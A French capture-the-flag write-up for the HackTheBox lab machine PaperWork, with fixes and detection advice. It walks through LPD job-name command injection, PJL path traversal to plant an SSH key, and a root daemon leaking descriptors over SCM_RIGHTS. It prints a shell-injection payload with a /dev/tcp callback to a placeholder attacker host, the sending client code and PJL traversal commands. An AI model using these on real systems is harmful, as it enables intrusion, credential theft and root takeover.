---
id: "HTB-2026-PAPERWORK"
title: "HTB PaperWork : writeup Injection LPD (Facile Linux)"
seoTitle: "HTB PaperWork : writeup Injection LPD"
seoDescription: "Writeup HTB PaperWork (paperwork.htb), Linux facile : injection de commande LPD, traversée PJL vers archivist, puis fuite de fd SCM_RIGHTS jusqu'à root."
excerpt: "Writeup HTB PaperWork (paperwork.htb), Linux facile : injection de commande LPD, traversée PJL vers archivist, puis fuite de fd SCM_RIGHTS jusqu'à root."
date: "2026-12-08"
updated: "2026-12-08"
retired: "2026-10-15"
tags: ["WRITEUP", "HACKTHEBOX", "LINUX", "EASY", "LPD", "PJL", "PATH-TRAVERSAL", "SCM-RIGHTS"]
category: "WRITEUP"
platform: "HACKTHEBOX"
target_os: "LINUX"
difficulty: "EASY"
icon: "Terminal"
author: "0x7CC"
published: true
---



## Trois services, trois frontières

La chaîne est **téléchargement du processeur d’archives → injection de commande dans le nom de travail LPD → shell `lp` → traversée de chemin dans un service PJL local → lecture de `user.txt` puis clé SSH de `archivist` → fuite de descripteurs par `SCM_RIGHTS` depuis `paperwork-daemon` → mot de passe administrateur → `su root`**. Chaque étape change d’identité : `lp` pour le service d’impression, `archivist` pour le service PJL et pour SSH, puis root. Lire un fichier à travers un service n’est pas exécuter une commande comme son propriétaire, et recevoir un descripteur n’est pas encore devenir root : il faut encore une authentification `su`.

`paperwork.htb` désigne l’hôte du laboratoire. `<ATTACKER_IP>` représente l’adresse du poste de test sur le VPN du laboratoire. Les flags, le mot de passe administrateur et la clé publique sont retirés. Les commandes concernent uniquement la machine autorisée.

## Lire le code que la cible distribue

La découverte TCP montre SSH, HTTP et un service personnalisé nommé `Archive_Printer` sur le port 1515. Le service HTTP redirige vers `paperwork.htb`, qu’il faut résoudre localement avant d’ouvrir le site. La page d’accueil annonce une conformité au protocole RFC 1179, une file `archive_intake` et un processeur interne `paperwork-archive-v1.02`. RFC 1179 décrit le protocole LPD, l’ancien protocole d’impression réseau d’Unix : un client envoie une commande, puis un fichier de contrôle qui décrit le travail, dont une ligne `H`, une ligne `P` et une ligne `J` qui porte le nom du travail.

La page propose aussi de télécharger le processeur d’archives :

```bash
curl -O http://paperwork.htb/download/archive
unzip archive
sed -n '1,240p' server.py
```

C’est l’étape qui oriente toute la suite. Plutôt que de deviner une vulnérabilité à partir d’une bannière, on lit l’implémentation. Le code extrait le champ `J` du fichier de contrôle et l’insère dans une commande shell :

```python
subprocess.Popen(f"echo 'Archive: {job_name}' >> /tmp/archive.log", shell=True)
```

**Le concept.** Avec `shell=True`, Python ne lance pas `echo` directement : il passe toute la chaîne à un shell, qui l’interprète. Une f-string insère `job_name` tel quel. Si ce nom contient une apostrophe, il peut refermer la chaîne entre apostrophes ouverte par le code, et ce qui suit peut devenir une nouvelle commande. Le défaut n’est donc pas l’écriture dans un journal, mais le fait qu’une donnée venue du réseau soit traitée comme de la syntaxe shell.

## Injecter une commande dans le nom de travail

Le nom de travail utilisé dans le laboratoire a cette forme :

```text
x'; bash -c "id >& /dev/tcp/<ATTACKER_IP>/4444"; echo '
```

Voici la commande finale, obtenue en remplaçant `{job_name}` par ce nom :

```bash
echo 'Archive: x'; bash -c "id >& /dev/tcp/<ATTACKER_IP>/4444"; echo '' >> /tmp/archive.log
```

Le premier `'` du nom ferme la chaîne ouverte par `echo 'Archive: `, `;` lance une nouvelle commande, `bash -c` avec la redirection `/dev/tcp` ouvre une connexion de rappel vers le poste de test, et le `echo '` final absorbe la fin ` >> /tmp/archive.log` de la commande d’origine.

Le travail est envoyé au service LPD avec un petit client Python qui suit le protocole : une commande de réception de travail (`\x02`) suivie du nom de file, puis l’envoi du fichier de contrôle contenant les lignes `H`, `P` et `J`.

```python
content = f"Hlocalhost\nPuser\nJ{job}\n".encode()

s = socket.create_connection((host, port), timeout=5)
s.sendall(b"\x02" + queue.encode() + b"\n")
s.recv(1)
s.sendall(b"\x02" + str(len(content)).encode() + b" cfA001localhost\n")
s.recv(1)
s.sendall(content + b"\x00")
s.close()
```

Avec un écouteur sur l’interface VPN, la connexion de rappel renvoie :

```text
uid=7(lp) gid=7(lp) groups=7(lp)
```

Ce résultat établit deux choses : le code injecté s’est exécuté, et il s’est exécuté comme `lp`, l’identité du service, pas comme root. Si aucune connexion n’arrive, vérifier l’écouteur, l’adresse de rappel, puis l’équilibrage des apostrophes dans le nom de travail avant de conclure que l’injection échoue.

## Traverser le système de fichiers par PJL

L’énumération locale depuis le contexte `lp` révèle un second service, lancé comme `archivist` et à l’écoute uniquement en local :

```text
archivist /usr/bin/python3 /home/archivist/printer/jetdirect.py 9100 /home/archivist/printer/ /home/archivist/printer/logs/commands.log
127.0.0.1:9100 LISTEN
```

Le port 9100 est celui de JetDirect, le protocole d’impression brute de HP. PJL (Printer Job Language) est le langage de commandes qui l’accompagne ; certaines imprimantes y exposent un petit système de fichiers. Une première commande d’identification confirme que le service répond :

```bash
printf '@PJL INFO ID\r\n' | nc 127.0.0.1 9100
```

```text
HP LASERJET 4ML
```

La commande `FSDIRLIST` liste un répertoire. Avec `NAME="0:\\..\\"`, elle remonte d’un niveau :

```text
@PJL FSDIRLIST NAME="0:\\..\\" ENTRY=1 COUNT=50
```

La réponse contient `.bashrc`, `.ssh` et `user.txt`, c’est-à-dire le contenu du répertoire personnel d’`archivist`, au-dessus de `/home/archivist/printer/`.

**Le concept.** Une traversée de chemin apparaît quand un service construit un chemin à partir d’une entrée utilisateur sans vérifier que le résultat reste dans le répertoire prévu. Ici, le gestionnaire « normalise les chemins sans empêcher la traversée `..` ». Le préfixe `0:` des chemins ne bloque pas cette remontée.

Attention au sens des noms. Dans ce service, `FSUPLOAD` **lit** un fichier du serveur et le renvoie au client, tandis que `FSDOWNLOAD` **écrit** un fichier sur le serveur. `FSUPLOAD` lit ainsi `user.txt` :

```text
@PJL FSUPLOAD NAME="0:\\..\\user.txt" OFFSET=0
```

C’est une lecture à travers le service, exécuté comme `archivist`. Elle ne donne pas encore de session `archivist`.

Le code du service montre que `FSDOWNLOAD` n’exige que `NAME` suivi de `SIZE` :

```python
m = re.search(r'NAME\s*=\s*"([^"]+)"\s*SIZE\s*=\s*(\d+)', command, re.I)
```

La même traversée permet donc d’écrire une clé publique SSH dans `~archivist/.ssh/authorized_keys` :

```text
@PJL FSDOWNLOAD FORMAT:BINARY NAME="0:\\..\\.ssh\\authorized_keys" SIZE=<key_length>
<public_key>
```

SSH accepte ensuite la clé correspondante :

```bash
ssh -i id_ed25519 archivist@paperwork.htb
```

```text
uid=1000(archivist) gid=1000(archivist) groups=1000(archivist)
```

La lecture d’un fichier et l’écriture d’une clé sont deux capacités distinctes du même défaut. La seconde transforme une traversée en accès interactif, parce que SSH fait confiance au contenu de `authorized_keys`.

## Comprendre la fuite de descripteurs par SCM_RIGHTS

`paperwork-daemon` est un service Python exécuté par root :

```text
root /usr/bin/python3 /usr/bin/paperwork-daemon
```

Au démarrage, il ouvre un fichier de configuration administrateur :

```python
admin_fd = os.open("/etc/paperwork/admin_pins.conf", os.O_RDONLY)
```

Il expose aussi un socket Unix, `/run/paperwork/mgmt.sock`, accessible au groupe `archivist` :

```python
s.bind(socket_path)
os.chmod(socket_path, 0o660)
os.chown(socket_path, 0, 1000)
```

**Le concept.** Sous Unix, un descripteur de fichier est une entrée dans la table des fichiers ouverts d’un processus. Les sockets Unix peuvent transmettre un descripteur d’un processus à un autre grâce aux données auxiliaires `SCM_RIGHTS`. Le destinataire reçoit alors un **nouveau descripteur vers le même fichier ouvert**, avec les droits qu’avait l’émetteur au moment de l’ouverture. Les permissions du fichier sur le disque ne sont pas revérifiées à la réception. Si un processus root a ouvert un fichier réservé à root et en transmet le descripteur à un utilisateur ordinaire, cet utilisateur peut le lire.

Dans le laboratoire, voici ce que fait le démon. Si le journal des commandes de l’imprimante contient `FSQUERY`, `FSUPLOAD` ou `FSDOWNLOAD`, le démon envoie au client deux descripteurs : celui du journal et celui de la configuration administrateur déjà ouverte.

```python
if any(trigger in content for trigger in ["FSQUERY", "FSUPLOAD", "FSDOWNLOAD"]):
 return True

evidence_bundle = array.array("i", [log_fd, admin_fd])
conn.sendmsg([msg], [(socket.SOL_SOCKET, socket.SCM_RIGHTS, evidence_bundle)])
```

Le client utilisé comme `archivist` se connecte au socket, récupère les descripteurs dans les données auxiliaires et lit leur contenu :

```python
sock = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
sock.connect("/run/paperwork/mgmt.sock")

fds = array.array("i")
msg, ancdata, flags, addr = sock.recvmsg(4096, socket.CMSG_LEN(8))

for level, typ, data in ancdata:
 if level == socket.SOL_SOCKET and typ == socket.SCM_RIGHTS:
 fds.frombytes(data[:len(data) - (len(data) % fds.itemsize)])

for fd in fds:
 os.lseek(fd, 0, 0)
 print(os.read(fd, 4096).decode(errors="replace"))
```

Le second descripteur contient le mot de passe administrateur :

```text
ADMIN_PASSWORD=<ADMIN_PASSWORD>
```

Ce mot de passe fonctionne avec `su` vers root :

```bash
printf '<ADMIN_PASSWORD>\n' | su -c 'id; cat /root/root.txt' root
```

```text
uid=0(root) gid=0(root) groups=0(root)
```

La fuite du descripteur est une divulgation de secret. Le passage à root n’a lieu qu’à l’authentification `su`, qui réussit ici.

## Distinguer ce que prouve chaque étape

| Étape | Observation dans les notes | Ce qui reste à démontrer |
| --- | --- | --- |
| Code du processeur | `server.py` insère `job_name` dans une commande `shell=True`. | Rien de plus à ce stade : l’exécution est prouvée par l’étape suivante. |
| Injection LPD | La connexion de rappel renvoie `uid=7(lp)`. | Une exécution root : l’identité obtenue est `lp`. |
| Traversée PJL | `FSDIRLIST` avec `..` liste le répertoire personnel d’`archivist`. | Un shell `archivist`. |
| Écriture PJL | Une clé publique est écrite dans `authorized_keys`, puis SSH fonctionne. | Des droits supérieurs à ceux d’`archivist`. |
| SCM_RIGHTS | Le second descripteur contient `ADMIN_PASSWORD`. | Que ce mot de passe ouvre une session root. |
| `su` | `uid=0(root)`. | — |

## Corriger et retester

**Injection LPD.** Ne plus passer par un shell : écrire la ligne de journal avec les entrées-sorties de Python, ou lancer `subprocess.Popen([...])` avec une liste d’arguments et sans `shell=True`. Le retest envoie un nom de travail contenant des métacaractères shell : il doit apparaître littéralement dans le journal, sans exécution.

**Traversée PJL.** Après avoir joint le chemin demandé au répertoire racine et l’avoir normalisé, vérifier que le résultat reste sous cette racine, par exemple avec `os.path.commonpath`. Restreindre l’accès réseau au service PJL, déjà limité à `127.0.0.1`, ne suffit pas ici, puisqu’un shell `lp` local peut l’atteindre. Le retest vérifie qu’un listage, une lecture et une écriture avec `..` sont refusés, tandis que les commandes légitimes dans `/home/archivist/printer/` fonctionnent toujours.

**Fuite de descripteurs.** Ne jamais transmettre à un client moins privilégié un descripteur ouvert par root sur un fichier sensible. Si le client a besoin du journal, lui envoyer une copie du contenu, pas le descripteur, et ne jamais y joindre celui de la configuration administrateur. Revoir aussi la condition de déclenchement : elle dépend du contenu d’un journal de commandes d’imprimante, ce qui en fait un mauvais critère d’autorisation. Les notes citent la logique du démon qui renvoie vrai lorsque le journal contient `FSQUERY`, `FSUPLOAD` ou `FSDOWNLOAD`, puis construit un `evidence_bundle` de descripteurs et le passe à `conn.sendmsg` avec `SCM_RIGHTS`.

**Secrets.** Renouveler le mot de passe administrateur exposé. Retirer la clé SSH ajoutée dans `authorized_keys` d’`archivist`.

Côté détection, surveiller les noms de travaux LPD contenant des métacaractères shell, les commandes PJL contenant `..`, les écritures dans `authorized_keys` et les connexions au socket `/run/paperwork/mgmt.sock` depuis un compte non administrateur.

## Références

- Notes de lab : `rstride/htb` `box/linux/easy/paperwork/`
- [HavocSec — HTB Paperwork](https://havocsec.dev/pentesting/hackthebox/htb-paperwork-complete-writeup---lpd-command-injection-pjl-path-traversal--scm_rights-fd-leak) (retrait : 15 oct. 2026)
